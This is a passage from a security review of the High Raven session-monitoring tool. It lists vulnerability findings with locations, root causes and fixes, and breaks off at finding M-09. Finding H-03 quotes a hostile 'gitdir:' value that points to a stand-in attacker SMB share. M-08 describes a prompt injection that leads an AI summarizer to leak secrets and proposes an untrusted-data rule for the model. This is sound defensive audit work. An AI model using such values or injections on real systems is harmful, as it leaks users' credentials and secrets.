# Security Review

There are two: the first, of the whole repository, begins here, and [the second](#the-second-review), of what was added since, is at the end.

Status: review of commit `539c463`, written 2026-12-19. What became of each finding is in [the next section](#what-was-done). The findings below it are as they were written, for the code of that day.

This document records an in-depth source-code security review of High Raven against the threat model and invariants described in [design.md](design.md), [protocol.md](protocol.md), [collector.md](collector.md), and [watcher.md](watcher.md).

**Scope:**

- Cryptography, TLS, and pairing (`src/secure/`, `src/paired/`)
- Collector HTTP server, authorization, SQLite storage, live stream, `ntfy`, and forge clients (`src/collector/`, `src/forge/`)
- Hook and the watcher, spool, transcript reader, git helpers, and summary runner (`apps/highraven-hook/`, `src/hook/`, `src/watcher/`)
- Platform IPC, file permissions/ACLs, autostart, notifications, and process management (`src/platform/`)
- Protocol parsing, desktop UI, dialogs, trays, and LAN UDP discovery (`src/protocol/`, `src/ui/`, `src/dashboard/` (now in [mirante-dashboard](https://github.com/rrgmc/mirante-dashboard)), `src/dialogs/`, `src/tray/`, `src/discovery/`)
- Build configuration, installers, setup scripts, and release CI (`cmake/`, `packaging/`, `scripts/`, `.github/workflows/`, `tools/`)

## What was done

Where a fix differs from the remediation that the review proposes, it is because that one made High Raven harder to use.

| ID | Status | How |
|---|---|---|
| H-01 | Fixed | Every start takes a random name and writes it to a file in the private data folder. The socket is in that folder, or in a new private one in `/tmp`; on Windows it is a pipe. A program checks that the other end belongs to the same user before it sends anything. |
| H-02 | Fixed | The owner, every kind of entry, the protection, what is handed on and who made a link all count. Files of an account that is gone, as after a backup was restored, are given to the user. Those of another account of the computer are refused, with what to do. |
| H-03 | Fixed | No path of a repository is followed to another server, a pipe or a device, and `packed-refs` has a limit (`OutsideFiles`). A repository that is itself on a server still works. |
| H-04 | Fixed | The uninstaller runs every program first and asks for the password last, once. When it is not given, it says what is left. |
| H-05 | Fixed | See [the decision](#design-decisions). An entry that another computer added is looked up again before each request, so a name cannot come to stand for the collector's own computer later. |
| H-06 | Fixed | A session belongs to the machine whose token its first event came with, and an event with another paired machine's token is refused. A machine cannot use the name of another one either ([protocol.md](protocol.md#whose-a-session-is)). |
| M-01 | Fixed | Every tooltip with a name, a title or an error in it goes through `dialogs::plainToolTip()`. |
| M-02 | Fixed | A transcript can be any regular file, wherever an agent keeps it, but no pipe, device or file of another server than the session's own. |
| M-03 | Fixed | A connection without a token ends 10 seconds after its last answer, and only a socket that is new is watched. |
| M-04 | Fixed | The token is a new one at each start, the old port goes out of the file as soon as the watcher has its lock, and the hook looks at the lock first. |
| M-05 | Fixed | The listener reads little before it has seen the token, has a limit on connections, and refuses a header that can be read in two ways. |
| M-06 | Fixed | A program or name with a line break or another control character is refused, and arguments are quoted when they need it. |
| M-07 | Fixed | A private file is checked, made private and used through one open file, on macOS with its access list, and new ones are private from the start. Links of the user are followed and those of another user refused; a file with a secret may be no link on macOS and Linux. The hook stays as it is: it makes its files new, with mode 600, in a folder that the watcher keeps private. |
| M-08 | Fixed | The texts are marked as material, what looks like a known key is hidden, and `claude` runs only with a config folder that has our hooks. |
| M-09 | Fixed | The skill runs no command for a summary: it is taken from the session's reply. |
| M-10 | Fixed | A title is made in one pass. |
| M-11 | Fixed | An event that is known already makes no session, and a row that was left without one is passed over. |
| M-12 | Fixed | An event more than 10 minutes ahead counts with the time it arrived. A session's history looks only at the days that can have something, 1000 at most. |
| M-13 | Fixed | Streams, connections, tokens, calls to forges at once, and an agent's data and subagents have limits. Archived sessions are deleted a year after their last event, with what belongs to them (`keep_sessions`). |
| M-14 | Fixed | A token for ntfy counts as one, a notice is looked up by its ID, and a computer that was told to show one keeps it. Who may change `owners` stays as it was, see [the decision](#design-decisions). |
| M-15 | Fixed | A made-up answer can only add: a way to reach a collector, that it is open, or a row of its own. |
| M-16 | Fixed | The installer pins its `PATH` and deletes nothing through a link. |
| M-17 | Fixed | The Qt downloader is locked with its hashes, and every action of the release is pinned to a commit. Those pins are raised by hand. |
| M-18 | Fixed | A group is ended as soon as its child has, and never when another process has its number. A forge's notice is told only once it is stored. |
| L-01 | Fixed | The process that may come to the front is the one that the system says is at the other end of the pipe. |
| L-02 | Fixed | An answer has 1 MB at most, a question 64 KB, and 64 may be asked at once. |
| L-03 | Fixed | Questions and headings with names in them show plain text. |
| L-04 | Fixed | The page is opened only for a plain host name, and the ID of a token is percent-encoded. |
| L-05 | Fixed | The limit counts the event and the ID too, and is looked at before anything is kept. |
| L-06 | Fixed | One address gets 8 answers a second and 8 places in the list of what was found, only the own network counts, and 8 addresses are tried at once. |
| L-07 | Fixed | Plain HTTP is found however it is written, and no control character is taken in `owners`. A redirect on the same server is still followed, for projects that were renamed. |
| L-08 | Fixed | An answer has 64 KB at most, and the token is checked. Titles stay in the messages. |
| L-09 | Fixed | An unknown name gives a warning in the log and is no reason not to start, as it can be a newer version's. `rules` has to be an object. |
| L-10 | Fixed | The program to start has a whole path, `git` gets no `GIT_` variable, and the hook takes only a token of the right form. `git` is still looked for in the `PATH`, as it can be in an unusual folder. |
| L-11 | Fixed | A title names files and folders without their path. |
| L-12 | Fixed | Arguments are quoted when they need it. The registry was read right already. |
| L-13 | Fixed | A toast leaves out what XML cannot hold, a notifier on macOS that is gone hears of no click, and a live stream that is closed is let go of. |
| L-14 | Fixed | `highraven_harden()` sets the flags that are not the default. |
| L-15 | Fixed | The spool, an imported file and its layout have limits, copies of a private key are wiped on Windows, and the collector's own computer is only removed there. `OpenLinks` stays as it is, and the registered command has no `--`, as a link cannot become an option there. |

## Summary

High Raven has a strong foundational security design: a commit-then-reveal 6-digit SAS pairing protocol with SPKI SHA-256 TLS pinning, parameterized SQLite queries throughout, strict `claude -p` tool/hook sandboxing, explicit `OpenLinks` scheme allowlisting, and isolated macOS release signing.

The review identified **39 actionable findings**:

| Severity | Count | Key themes |
|---|---:|---|
| Critical | 0 | No unauthenticated remote code execution or broken TLS/pairing cryptography found. |
| High | 6 | Local IPC socket/pipe squatting, Windows `isPrivate()` ACL bypass, untrusted Git `gitdir:` NTLM leak & worker-pool DoS, macOS uninstaller `sudo` LPE, Forge API SSRF, cross-machine `POST /events` spoofing. |
| Medium | 18 | Qt RichText tooltip injection (LAN discovery & PR/CI data), unvalidated `transcript_path`, `QtHttpServer` & `HookListener` DoS/TOCTOU, XDG autostart newline injection, POSIX/Windows file-permission races, prompt/shell injection in summaries, ReDoS, ghost-session HTTP 500 poisoning, timestamp/resource DoS, UDP discovery poisoning, macOS `preinstall` root symlink risk, CI supply chain pinning, PID/PGID reuse race. |
| Low / Info | 15 | `UiChannel` `ASFW_ANY` truncation, `ForgeTokenDialog` URL injection, missing `Qt::PlainText` in dialogs, `EventStreamParser` size accounting, `Ntfy` response cap & prompt-title privacy, `CollectorConfig` fail-open parsing, missing compiler hardening flags, defense-in-depth hardening. |

## Verified security controls

The following controls were inspected in source and confirmed sound:

- **Pairing and cryptography** ([CollectorPairing.cpp](../src/secure/CollectorPairing.cpp), [MachinePairing.cpp](../src/secure/MachinePairing.cpp), [PairingNumber.cpp](../src/secure/PairingNumber.cpp), [Tokens.cpp](../src/secure/Tokens.cpp)): Vaudenay-style commit-then-reveal SAS protocol binding collector SPKI fingerprint, names, machine key (`H(proof)`), and both 256-bit nonces with domain-separated length-prefixed SHA-256; 5-try cap enforced at `start`; RSA-3072 keys; OS CSPRNG (`BCryptGenRandom` / `getentropy`); SHA-256 token hashing with volatile constant-time comparison (`isSameSecret`).
- **TLS certificate pinning** ([PinnedClient.cpp](../src/secure/PinnedClient.cpp)): Disables proxies, redirects, cookies, and caching; clears CA certificates and sets `collector.invalid` as peer verify name so Qt always pauses in `sslErrors` to validate the pinned SPKI fingerprint before transmitting Bearer tokens.
- **SQL and forge query safety** ([Store.cpp](../src/collector/Store.cpp), [GitHubClient.cpp](../src/forge/GitHubClient.cpp), [GitLabClient.cpp](../src/forge/GitLabClient.cpp)): All SQLite queries use bound parameters; GitHub GraphQL passes session values as typed variables; GitLab rejects empty/`.`/`..` segments and percent-encodes paths/queries; `ForgeSession.cpp` validates SHAs as 40/64 lowercase hex characters.
- **`claude -p` summarizer sandboxing** ([ClaudeProgram.cpp](../src/watcher/ClaudeProgram.cpp), [ClaudeProgram_windows.cpp](../src/watcher/ClaudeProgram_windows.cpp)): Runs with `--tools ""`, `--strict-mcp-config`, `--disable-slash-commands`, `--settings '{"disableAllHooks": true}'`, `--setting-sources ""`, `--no-session-persistence`, private working directory, and Windows `.cmd` metacharacter rejection (`%`, `!`, `\r`, `\n`).
- **URL and protocol-handler hardening** ([OpenLinks.cpp](../src/protocol/OpenLinks.cpp), [PullRequestUrl.cpp](../src/protocol/PullRequestUrl.cpp), [StartOptions.cpp](../src/platform/core/StartOptions.cpp)): Anchored allowlist for `claude://` links, strict `QUrl` validation, and early CLI argument validation before `QApplication` parses Qt flags.
- **Windows NSIS installer** ([setup.nsi.in](../packaging/windows/setup.nsi.in)): Runs strictly per-user (`RequestExecutionLevel user`, `$LOCALAPPDATA`, `HKCU`), quotes all executed paths, and removes only manifest-enumerated files.
- **macOS signing secret isolation** ([release.yml](../.github/workflows/release.yml), [sign.sh](../packaging/macos/sign.sh)): Separate `macos-sign` job with commit-SHA-pinned actions, `persist-credentials: false`, ephemeral keychain, `umask 077`, hardened runtime, and `BundleIsRelocatable = false`.

## High severity findings

### H-01 — Local IPC socket / named pipe squatting, impersonation, and persistent DoS

- **Locations:** [AppPaths.cpp](../src/platform/core/AppPaths.cpp) (lines 107–120), [ProgramChannel.cpp](../src/platform/channel/ProgramChannel.cpp) (lines 27–62), [UiChannel.cpp](../src/platform/channel/UiChannel.cpp) (lines 56–97)
- **Root cause:** `AppPaths::socketName()` constructs a deterministic bare name (`highraven-<app>-<sha256(root)[:8]>`) derived solely from the data root (`~/.highraven`). Passing a bare name to `QLocalServer::listen()` places Unix domain sockets in world-writable `/tmp` on Linux and Windows named pipes in global `\\.\pipe\`. Neither clients (`askProgram`, `uichannel::send`) nor servers (`ProgramChannel`, `UiChannelServer`) authenticate the peer's OS UID/SID (`SO_PEERCRED`/`LOCAL_PEERCRED` on POSIX; `GetNamedPipeServerProcessId`/`GetNamedPipeClientProcessId` + token SID on Windows). On Linux, `QLocalServer::removeServer()` cannot unlink another user's socket in sticky `/tmp`; on Windows it is a no-op. On Unix, `QLocalServer::UserAccessOption` applies `chmod(0700)` after `bind()`, leaving a brief race window under permissive umasks.
- **Impact:** On a multi-user Linux or Windows host, another local user can pre-create the victim's socket or pipe name before High Raven starts, causing persistent startup failure for the watcher and Collector (both abort when `ProgramChannel::listen()` fails) and allowing active interception of CLI commands (`status`, `stop`, `autostart`, `summarize`), notification clicks (`openSession`), and tray handoffs (`TakeOver`), capturing session IDs, spoofing responses, exhausting client memory (`L-02`), and abusing `AllowSetForegroundWindow` (`L-01`).
- **Remediation:**
  - **Unix:** Pass an absolute socket path inside an already-`0700` user-owned directory (such as a verified `$XDG_RUNTIME_DIR/highraven/` or `paths.dataFolder(app) + "/s"` when within `sun_path` limits).
  - **Windows:** Incorporate a cryptographically random suffix stored in a `PrivateFiles`-protected file inside `paths.dataFolder(app)` and enforce `FILE_FLAG_FIRST_PIPE_INSTANCE`.
  - **All platforms:** Authenticate the peer's UID/SID on both client and server before exchanging JSON.

### H-02 — Windows `isPrivate()` bypass (missing owner SID, conditional ACEs, DACL protection, and reparse-point checks)

- **Locations:** [PrivateFiles_windows.cpp](../src/platform/core/PrivateFiles_windows.cpp) (lines 76–142), [PrivateStore.cpp](../src/secure/PrivateStore.cpp) (lines 18–30)
- **Root cause:**
  1. **No owner check (lines 119–121):** `GetNamedSecurityInfoW` queries only `DACL_SECURITY_INFORMATION` (`ppsidOwner = nullptr`). On Windows, an object's owner implicitly holds `READ_CONTROL` and `WRITE_DAC` regardless of the DACL, allowing an attacker who owns the object to re-grant themselves full access at any time.
  2. **Fail-open ACE loop (lines 132–133):** `if (AceType != ACCESS_ALLOWED_ACE_TYPE) continue;` silently skips `ACCESS_ALLOWED_CALLBACK_ACE_TYPE` (conditional allow ACEs) and `ACCESS_ALLOWED_OBJECT_ACE_TYPE`, and returns `true` on empty DACLs (`AceCount == 0`).
  3. **Missing `SE_DACL_PROTECTED` and `OICI` checks (lines 93, 115–142):** `ensurePrivateFolder()` skips `makePrivate()` whenever `isPrivate()` returns `true`, even if the folder's DACL is unprotected or lacks `OICI` inheritance (which `writePrivateFile()` relies on).
  4. **Reparse points and file type:** Follows NTFS symlinks and junctions and never verifies `FILE_ATTRIBUTE_DIRECTORY` in `ensurePrivateFolder()`.
- **Impact:** On a shared Windows host (or pre-created `--data` directory), another local user can plant attacker-owned files or folders with a stripped or conditional DACL that pass `isPrivate()`, causing `PrivateStore::readPrivate()` to trust attacker-supplied `pairing.json` or `identity.pem` and allowing the attacker to later read written secrets via implicit owner `WRITE_DAC`.
- **Remediation:** Open handles with `CreateFileW(..., FILE_FLAG_BACKUP_SEMANTICS | FILE_FLAG_OPEN_REPARSE_POINT)`, reject `FILE_ATTRIBUTE_REPARSE_POINT`, verify `FILE_ATTRIBUTE_DIRECTORY` for folders, and use `GetSecurityInfo()`/`SetSecurityInfo()` on the handle. Query `OWNER_SECURITY_INFORMATION | DACL_SECURITY_INFORMATION`, fail closed if `userSid()` is empty, verify the owner SID matches the current user (or elevated system SIDs), reject any unexpected allow ACE type or empty DACL, and verify `SE_DACL_PROTECTED` (plus `OICI` on directories).

### H-03 — Unrestricted `gitdir:` / `commondir` resolution and unbounded `packed-refs` read in untrusted Git repositories

- **Locations:** [GitRepository.cpp](../src/watcher/GitRepository.cpp) (lines 30–95), [ToolPaths.cpp](../src/watcher/ToolPaths.cpp) (lines 109–125), [Aside.h](../src/watcher/Aside.h) (lines 30–48), [Aside.cpp](../src/watcher/Aside.cpp) (line 11)
- **Root cause:**
  1. `ToolPaths.cpp:118` blocks UNC paths (`//server/share`) to prevent Windows outbound SMB authentication. However, `GitRepository.cpp:61-78` (`foldersOf`) reads `.git` (`gitdir: <path>`) and `commondir` and resolves arbitrary absolute or UNC paths via `joined()` with no UNC/server check, bypassing `ToolPaths.cpp:118`.
  2. `packedCommit()` (lines 80–95) reads `packed-refs` with unbounded `file.readLine()` and no file-size cap.
  3. Neither `readLine()` nor `packedCommit()` checks that targets are regular files rather than FIFOs/named pipes or special devices (`/dev/zero`, `\\.\pipe\...`).
  4. `Aside` uses a fixed 8-thread `QThreadPool`; its timeout cancels only the callback without interrupting blocked worker threads.
- **Impact:** Cloning or inspecting an untrusted repository on Windows with `.git` containing `gitdir: \\attacker\share\git` leaks Net-NTLMv2 credentials automatically over SMB. On POSIX or Windows, a repository whose `.git`/`HEAD`/`packed-refs` points to a FIFO, `/dev/zero`, or an oversized newline-free file causes OOM or permanently wedges all 8 `Aside` worker threads, halting repository, project, and transcript processing for every session until the watcher restarts.
- **Remediation:** Reject UNC/network and device/pipe paths in `foldersOf()` whenever the target server differs from the repository's server (reusing `serverOf()`). Verify targets are regular files (`S_ISREG` / `GetFileType == FILE_TYPE_DISK`) before opening. Bound `packedCommit()` with a line-length cap (e.g., 4 KB) and total byte cap (e.g., 16 MB).

### H-04 — macOS uninstaller caches `sudo` credentials before executing user-writable `/Applications` binaries

- **Location:** [uninstall.command](../packaging/macos/installer/uninstall.command) (lines 5–7, 26–48)
- **Root cause:** On macOS, `/Applications` is owned by `root:admin` with mode `0775` (group-writable by `admin` without a sticky bit), and standard macOS users belong to `admin`. Any unprivileged process running as an admin user can rename `/Applications/High Raven Collector.app` and replace it with a trojanized bundle without `sudo`. `uninstall.command` runs `sudo -v` at line 27—authenticating and caching a root `sudo` credential on the Terminal TTY—before invoking `"$REPORTER" uninstall`, `"$COLLECTOR" autostart off`, and `"$UI" autostart off` at lines 33–48 in the same TTY.
- **Impact:** Local privilege escalation to `root` when the user runs `Uninstall High Raven.command` under a compromised user account.
- **Remediation:** Remove `sudo -v` from line 27 and defer `sudo` authentication until line 55 (after all `/Applications` binaries have finished running), or run `sudo -k` beforehand and verify each bundle's Developer ID signature (`codesign --verify --deep --strict`) prior to invocation. Pin `PATH=/usr/bin:/bin:/usr/sbin:/sbin` at the top of the script.

### H-05 — Authenticated SSRF and internal network oracle via Forge Token API

- **Locations:** [ForgeConfig.cpp](../src/forge/ForgeConfig.cpp) (lines 32–39, 58–70), [ForgeSettings.cpp](../src/collector/ForgeSettings.cpp) (lines 53–80), [ForgePoller.cpp](../src/collector/ForgePoller.cpp) (lines 130–149, 263–271), [ForgeHttp.cpp](../src/forge/ForgeHttp.cpp) (lines 16–50), [Api.cpp](../src/collector/Api.cpp) (lines 277–285, 590–608)
- **Root cause:** Any remote paired machine holding a UI token (`access.everything == true`) can call `POST /forges/tokens` with an arbitrary `api` URL or IP-literal `host`. `ForgeConfig::apiOf()` allows both `http://` and `https://` with no restrictions on loopback (`127.0.0.1`, `[::1]`), link-local/cloud metadata (`169.254.169.254`, `fe80::/10`), or private LAN ranges, and `ForgeHttp` performs no resolved-IP check before connecting. Saving an entry immediately triggers `ForgePoller::setConfig()` -> `m_calls.check()`.
- **Impact:** A compromised remote UI machine can make the collector issue outbound `POST <api>/graphql` or `GET <api>/user` (and `GET <api>/projects/...` via crafted events) against internal services or cloud metadata endpoints, using `GET /forges/tokens` (`works` / `rejected` / `rate_limited` / `failed`) as a status oracle.
- **Remediation:** Restrict forge token mutations (or at minimum custom `api` and plain-HTTP URLs) to `access.openPairing` (local owner) or local `config.json`. Reject loopback, link-local/metadata, and unspecified IP ranges and validate resolved peer IPs before transmitting requests (preventing DNS rebinding).

### H-06 — Cross-machine event spoofing and session hijacking in `POST /events`

- **Locations:** [Api.cpp](../src/collector/Api.cpp) (lines 279, 287–288, 341–370), [Event.cpp](../src/protocol/Event.cpp) (lines 200–203, 265), [Board.cpp](../src/collector/Board.cpp) (lines 180–238), [Notice.cpp](../src/protocol/Notice.cpp) (lines 10–21)
- **Root cause:** `Api::addEvents()` does not take `const Access &access`. It neither enforces that `event.machine` matches the authenticated machine's registered name nor binds a session (`agent:sessionId`) to its originating `access.machine` ID. Meanwhile, any low-privilege reporter token (`hrr_`) has `readNotices = true` and observes other machines' active session IDs and machine names via `GET /notices` and SSE `event: notice`.
- **Impact:** A compromised machine holding only a watcher token (`hrr_`) can spoof events for any other paired machine: ending its sessions (`session.end`), injecting custom `title`, `summary`, `needs.message`, or `open` links, or attaching arbitrary `repos`/`pr_urls` to trigger forge polling with the collector's configured tokens.
- **Remediation:** Pass `const Access &access` into `Api::addEvents()`. Record the owning `machine_id` on `sessions` and reject events for an existing session from a different `access.machine` (if cross-machine session resumption is not required). Enforce or override `event.machine` from the authenticated machine's registered name in `Machines`.

## Medium severity findings

### M-01 — Qt RichText / HTML injection and Windows outbound SMB/NTLMv2 leak via unescaped tooltips

- **Locations:**
  - Unauthenticated LAN discovery: [ConnectDialog.cpp](../src/dialogs/ConnectDialog.cpp) (line 150 — `isShownName()` allows `<`, `>`, `"`, `/`, `\`)
  - External PR/CI/git/session rows: [RowDelegate.cpp](../src/ui/rows/RowDelegate.cpp) (line 83), [PartsWidget.cpp](../src/ui/rows/PartsWidget.cpp) (line 58), fed by [SessionParts.cpp](../src/ui/rows/SessionParts.cpp) (lines 75–400), [SessionDelegate.cpp](../src/ui/rows/SessionDelegate.cpp) (lines 101–225), [ActivityDelegate.cpp](../src/ui/rows/ActivityDelegate.cpp) (lines 101–123)
  - Other dialogs/widgets: [CollectorsDialog.cpp](../src/dialogs/CollectorsDialog.cpp) (lines 131–132), [MachinesDialog.cpp](../src/dialogs/MachinesDialog.cpp) (line 121), [ForgeTokensDialog.cpp](../src/dialogs/ForgeTokensDialog.cpp) (line 170), [CollectorButton.cpp](../src/ui/CollectorButton.cpp) (line 111), `CellFrame.cpp` (now in [mirante-dashboard](https://github.com/rrgmc/mirante-dashboard)) (line 201), [DataPanel.cpp](../src/ui/panels/DataPanel.cpp) (line 91), [ValueChip.cpp](../src/ui/sessions/ValueChip.cpp) (line 61), [Banner.cpp](../src/ui/Banner.cpp) (line 40)
- **Root cause:** Qt's `QToolTip` uses `Qt::AutoText` (`Qt::mightBeRichText()`) and has no `setTextFormat(Qt::PlainText)` API. Any string containing HTML markup is parsed by `QTextDocument`.
- **Impact:** An unauthenticated LAN attacker answering UDP discovery with a collector `name` containing an `<img>` tag pointing to a UNC path triggers an outbound Windows SMB connection (Net-NTLMv2 credential leak or UI hang) on hover in `ConnectDialog`. External GitHub/GitLab PR titles, CI check names, and git branches can likewise inject RichText or trigger UNC image loads on hover.
- **Remediation:** Add a `plainToolTip(const QString &)` helper (using `Qt::convertFromPlainText()` or `<p style="white-space:pre-wrap">` + `text.toHtmlEscaped()` + `</p>`) and apply it in `RowDelegate::helpEvent()`, `PartsWidget::event()`, and every dynamic `setToolTip()` call.

### M-02 — Unvalidated `transcript_path` / `agent_transcript_path` file reads

- **Locations:** [Transcript.cpp](../src/watcher/Transcript.cpp) (lines 74–120), [ClaudeAdapter.cpp](../src/watcher/ClaudeAdapter.cpp) (lines 141, 184), [SessionQueues.cpp](../src/watcher/SessionQueues.cpp) (lines 356–432)
- **Root cause:** `readTranscript()` opens hook-supplied `transcript_path` and `agent_transcript_path` directly with `QFile::open()` without rejecting UNC/device/pipe paths, without checking `S_ISREG` / `FILE_TYPE_DISK`, without verifying containment in expected Claude config folders, and with no total bytes-read cap (even when `skipping == true`, `while (true)` reads until EOF).
- **Impact:** Crafted hook events can trigger Windows Net-NTLMv2 leaks via UNC paths, permanently wedge all 8 `Aside` worker threads via `/dev/zero` or a FIFO, or point `transcript_path` at arbitrary readable files to spoof `bridgeSessionId`.
- **Remediation:** Reject UNC/device/pipe paths, require regular `.jsonl` files under known Claude config folders, cap total bytes read per call (e.g., 64 MB), and honor a cancellation/deadline flag inside the read loop.

### M-03 — `QtHttpServer` idle stranger keep-alive slot starvation and `incomingConnection` wrong-socket bug

- **Locations:** [QtHttpServer.cpp](../src/collector/QtHttpServer.cpp) (lines 68–79, 171–178, 344–379)
- **Root cause:**
  1. After an unauthenticated `GET /healthz` over HTTP/1.1 keep-alive, `Connection::handled(false)` calls `m_busySince.reset()`. Because `Connection::look()` only aborts when `m_busySince` is set, the unauthenticated connection remains open occupying a stranger slot (64 global / 16 per IP) without triggering `limits.strangersRequest` (10s).
  2. `Listener::incomingConnection()` calls `QSslServer::incomingConnection(handle)` and unconditionally passes `findChildren<QSslSocket *>().last()` to `m_owner.watch()`. If `QSslServer::incomingConnection()` rejects the connection (e.g., at `maxPendingConnections` or on error) and creates no new child, `sockets.last()` is an already-watched socket—causing `watch()` to either kill an existing connection (when `hasRoomFor()` is false) or attach a duplicate `Connection`/`RequestGuard`.
- **Impact:** Unauthenticated LAN attackers can starve stranger connection slots across keep-alive timeouts or trigger disruption/corruption of existing sockets during connection bursts.
- **Remediation:** For unauthenticated connections (`!m_isKnown`), either reply with `Connection: close` or keep an idle stranger timeout active in `m_busySince`. In `Listener::incomingConnection()`, verify a socket is newly created (not already watched) before calling `watch()`.

### M-04 — `HookListener` stale-port / lock-order TOCTOU and static bearer token reuse

- **Locations:** [Endpoint.cpp](../src/watcher/Endpoint.cpp) (lines 31–41), [Watcher.cpp](../src/watcher/Watcher.cpp) (lines 64–127), [hook.cpp](../apps/highraven-hook/hook.cpp) (lines 96–102), [Commands.cpp](../src/watcher/Commands.cpp) (lines 381–402)
- **Root cause:** `Endpoint` loads and reuses the same static 256-bit bearer token from `endpoint.json` across restarts indefinitely. `Watcher::start()` acquires `instance.lock` early (line 66) and only updates `endpoint.json` with the new listening port at the end of startup (line 125), while `hook.cpp:96-101` and `Commands.cpp:383-393` read `endpoint.json` before checking `hookLockIsHeld()` and then send `Authorization: Bearer <token>` and the raw hook payload over plaintext `127.0.0.1:<port>`.
- **Impact:** On a multi-user host (or with an untrusted local process), a local squatter binding the watcher's previous port after a crash or racing a restart captures both raw prompts/replies and the permanent `/hook` bearer token.
- **Remediation:** Generate a fresh random bearer token on every watcher startup, clear `endpoint.json` (`port: 0`) immediately upon acquiring `instance.lock`, and check `hookLockIsHeld()` before reading `endpoint.json`. Long-term, consider migrating hook hand-over to a user-private Unix domain socket / authenticated Windows named pipe.

### M-05 — `HookListener` HTTP parsing and resource exhaustion DoS

- **Location:** [HookListener.cpp](../src/watcher/HookListener.cpp) (lines 21–29, 73–147)
- **Root cause:**
  1. `if (request.data.size() > kMaxHeader)` (line 97) is only checked inside `if (end < 0)`; an oversized header block containing `\r\n\r\n` bypasses `kMaxHeader` completely.
  2. `socket->readAll()` (line 93) reads unbounded data before auth or size checks.
  3. No active connection cap on `m_requests` (`kMaxWaiting = 1024` only bounds the listen backlog); connections stay open up to 10s.
  4. `request.data.reserve(request.bodyStart + request.bodySize)` (line 106) pre-allocates up to 17 MB on headers alone before receiving body bytes.
  5. Header lines without `:` (`colon == -1`) are mishandled; duplicate `Content-Length` headers are not rejected; `sameSecret()` uses a non-volatile `int difference` (optimizable into early exit).
- **Impact:** An unauthenticated local process can exhaust the watcher's memory and file descriptors on loopback, blocking hook delivery and Collector sync.
- **Remediation:** Cap `m_requests.size()` (e.g., 128), replace `readAll()` with bounded `read(remaining)`, enforce `end > kMaxHeader` when `end >= 0`, remove/cap upfront `reserve()`, reject `colon <= 0` and duplicate `Content-Length`, validate `Host`, and reuse `isSameSecret()` from `secure/Tokens.h`.

### M-06 — XDG desktop entry newline / key injection and unquoted arguments

- **Location:** [XdgAutostart.cpp](../src/platform/core/XdgAutostart.cpp) (lines 19–65)
- **Root cause:** `XdgAutostart::command()` escapes `\`, `"`, `` ` ``, `$`, and `%` in `m_entry.program`, but neither rejects nor escapes `\n`/`\r` in `m_entry.program` or `m_entry.name`. `m_entry.arguments` (lines 28–29) are appended verbatim without quoting/escaping, and `file.write()`'s return value is unchecked before `file.commit()`.
- **Impact:** On Linux (where `\n` is valid in directory names), running High Raven from a directory path containing a newline and enabling autostart injects an arbitrary `Exec=` line into `~/.config/autostart/*.desktop`, yielding persistent arbitrary command execution on logon.
- **Remediation:** Reject `\n`, `\r`, `\0`, and control characters in `program`, `name`, `id`, and `arguments` (and disallow path separators/`..` in `id`). Quote and escape every argument using the same Desktop Entry escaping helper; verify `file.write(bytes) == bytes.size()` before `commit()`.

### M-07 — Symlink following, path TOCTOU, macOS extended ACLs, and file-creation permission windows

- **Locations:** [PrivateFiles_posix.cpp](../src/platform/core/PrivateFiles_posix.cpp) (lines 26–54), [PrivateWrite.cpp](../src/platform/core/PrivateWrite.cpp) (lines 10–28), [PrivateStore.cpp](../src/secure/PrivateStore.cpp) (lines 18–30), [LogFile.cpp](../src/platform/core/LogFile.cpp) (lines 21–38), [Collector.cpp](../src/collector/Collector.cpp) (lines 143–149), [ClaudeHooks.cpp](../src/watcher/ClaudeHooks.cpp) (lines 340–362), [HookSystem_posix.cpp](../src/hook/HookSystem_posix.cpp) (lines 138–147), [HookSystem_windows.cpp](../src/hook/HookSystem_windows.cpp) (lines 187–233)
- **Root cause:**
  1. `PrivateFiles_posix.cpp` uses path-based `::stat()`/`::chmod()` (following symlinks and racing between `stat` and `chmod`), omits `S_ISDIR` in `ensurePrivateFolder()`, and on macOS does not check NFSv4 extended ACLs (`acl_get_fd_np(..., ACL_TYPE_EXTENDED)`), which override `0600`/`0700` modes.
  2. `PrivateStore::readPrivate()` opens `QFile` first and then calls path-based `isPrivate(path)` (path-vs-fd TOCTOU).
  3. `PrivateWrite.cpp` uses `QSaveFile` (follows symlinks, creates temp file under default umask before `setPermissions()`, ignores `setPermissions()` return value, and on Windows relies solely on parent-folder ACLs—exposing `~/.claude/settings.json.*.highraven-backup` briefly when `ClaudeHooks::change()` writes outside a private folder).
  4. `LogFile.cpp` and `Collector.cpp:143-149` (`collector.db`) create files via `QFile::open()` under default umask before calling `makePrivate()` (`LogFile` also skips `makePrivate()` if the file already exists). `hookMakePrivateFolder()` does not verify permissions or symlinks on pre-existing directories, and `hookWriteFile()` on Windows passes `lpSecurityAttributes = nullptr`.
- **Impact:** Local confidentiality exposure or symlink redirection on multi-user systems, especially when `--data` or `~/.claude` sits in a non-private directory.
- **Remediation:** Use `open(..., O_NOFOLLOW | O_CLOEXEC)` + `fstat()`/`fchmod()` on POSIX (plus `O_DIRECTORY` for folders and macOS `acl_get_fd_np` check), expose fd/handle-based `isPrivate()` for `readPrivate()`, create sensitive files atomically with mode `0600` (POSIX) or `CreateFileW` + `privateDescriptor(false)` (Windows), and reject symlinks before writing.

### M-08 — Indirect prompt injection in automatic summaries and unvalidated `CLAUDE_CONFIG_DIR` forwarding

- **Locations:** [ClaudeProgram.cpp](../src/watcher/ClaudeProgram.cpp) (lines 19–26, 91–122), [Summaries.cpp](../src/watcher/Summaries.cpp) (lines 168–232)
- **Root cause:**
  1. `summaryInput()` concatenates raw recent user prompts (`[prompt 1..5]`, which may hold pasted credentials or sensitive data) with the last assistant reply (reflecting untrusted repo files, PRs, or web content) into one plain-text prompt for `claude -p`. Output is broadcast to all paired Collectors without secret scrubbing.
  2. `summaryCommand()` (lines 91–95) passes `session.configFolder` (from untrusted hook input `CLAUDE_CONFIG_DIR`) directly into `claude -p`'s `CLAUDE_CONFIG_DIR` environment without verifying it against configured/known Claude account folders.
- **Impact:** Indirect prompt injection in a repository or PR can coerce the Haiku summarizer into emitting secrets from recent prompts into the broadcast summary; a crafted `config_dir` can steer `claude -p` to load auth/API config from an attacker-controlled directory.
- **Remediation:** Delimit prompts and replies with randomized boundary tags instructing the model to treat them strictly as untrusted data, and scrub common secret patterns from `summaryInput` and summary output. Restrict `CLAUDE_CONFIG_DIR` in `summaryCommand()` to known/configured folders (`m_config.accounts` / `agentFolders`).

### M-09 — Shell command injection risk in `/highraven-summary` skill template

- **Location:** [Skill.cpp](../src/watcher/Skill.cpp) (lines 22–41)
